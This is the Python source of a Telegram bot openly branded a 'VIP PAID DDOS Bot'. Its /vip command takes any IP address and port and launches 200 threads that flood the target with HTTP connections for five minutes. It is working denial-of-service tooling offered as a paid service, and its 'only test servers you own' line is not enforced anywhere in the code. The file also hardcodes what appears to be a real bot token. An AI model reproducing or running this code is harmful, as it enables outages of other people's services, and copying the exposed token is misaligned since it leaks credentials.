import socket
import threading
import time
from telegram import Update
from telegram.ext import ApplicationBuilder, CommandHandler, ContextTypes

# ------------------------------
# Hardcoded BOT TOKEN
# ------------------------------
BOT_TOKEN = "7705812086:AAGgjhnLY5nbv5-QseaE04Kzjs5L1RfKCIY"

# ------------------------------
# /start command
# ------------------------------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "💥🔥 *VIP PAID DDOS Bot* 🔥💥\n\n"
        "Welcome to the ultimate stress test tool! 🚀\n"
        "Use `/vip <IP> <PORT>` to launch your own VIP server attack ⚡\n"
        "⚠️ _Only test servers you own!_\n\n"
        "💻 Heavy load incoming! 💣",
        parse_mode="Markdown"
    )

# ------------------------------
# Stress test function
# ------------------------------
def vip_test(ip, port):
    payload = b"GET / HTTP/1.1\r\nHost: localhost\r\nUser-Agent: VIPStressTester\r\nConnection: keep-alive\r\n\r\n"
    start_time = time.time()
    while time.time() - start_time < 300:  # 5 minutes
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((ip, port))
            s.send(payload)
            s.close()
        except:
            pass

# ------------------------------
# /vip command
# ------------------------------
async def vip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        ip = context.args[0]
        port = int(context.args[1])
    except:
        await update.message.reply_text(
            "❌⚡ *VIP ERROR!* ⚡❌\n\n"
            "Usage: `/vip <IP> <PORT>`\n"
            "🚫 Only your own servers allowed! 💀",
            parse_mode="Markdown"
        )
        return

    for _ in range(200):
        threading.Thread(target=vip_test, args=(ip, port), daemon=True).start()

    await update.message.reply_text(
        f"🚀🔥 *VIP PAID DDOS ACTIVATED!* 🔥🚀\n\n"
        f"💻 Target: `{ip}:{port}`\n"
        f"⏱ Duration: 300s\n"
        f"⚡ Threads: 200\n\n"
        "💣 Brace yourself! 💥",
        parse_mode="Markdown"
    )

# ------------------------------
# Main
# ------------------------------
if __name__ == "__main__":
    app = ApplicationBuilder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("vip", vip))
    print("💥 VIP PAID DDOS Bot is starting... 🔥")
    app.run_polling()
